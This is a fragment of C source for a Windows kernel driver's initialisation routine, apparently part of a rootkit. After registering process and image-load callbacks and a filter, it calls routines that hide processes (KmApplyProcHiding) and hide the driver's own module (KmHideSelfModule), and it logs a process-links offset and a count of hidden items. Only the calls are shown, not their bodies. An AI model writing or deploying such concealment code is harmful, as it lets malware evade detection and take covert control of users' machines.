    drv->DriverUnload = KmDriverUnload;

    for (ULONG i = 0; i <= IRP_MJ_MAXIMUM_FUNCTION; i++) drv->MajorFunction[i] = KmDispatch;
    KmTrace(2);

    KmInitProtOffsets();
    if (NT_SUCCESS(AuxKlibInitialize())) g_auxOk = TRUE;
    KmReloadPolicy();
    KmTrace(3);
    KmSyncCallbacks();
    KmDevSync();
    KmTrace(4);
    if (NT_SUCCESS(PsSetCreateProcessNotifyRoutineEx(KmProcNotify, FALSE))) g_procNotifyOn = TRUE;
    if (NT_SUCCESS(PsSetLoadImageNotifyRoutine(KmLoadImageNotify))) g_loadNotifyOn = TRUE;
    KmStartFilter();
    KmTrace(6);
    KmApplyProcHiding();
    KmTrace(7);
    KmHideSelfModule();
    KmTrace(8);

    if (!NT_SUCCESS(PsCreateSystemThread(&g_workerHandle, THREAD_ALL_ACCESS, NULL, NULL, NULL, KmWorkerThread, NULL))) {
        g_workerHandle = NULL;
    } else {
        ObReferenceObjectByHandle(g_workerHandle, THREAD_ALL_ACCESS, NULL, KernelMode, (PVOID*)&g_worker, NULL);
    }

    DbgPrint("[WCRK-KM] loaded (linksOff=0x%X hidden=%lu filter=%d regcb=%d)\n",
        g_apLinksOff, g_hiddenCount, g_filterOn ? 1 : 0, g_regCbOn ? 1 : 0);
    return STATUS_SUCCESS;
}
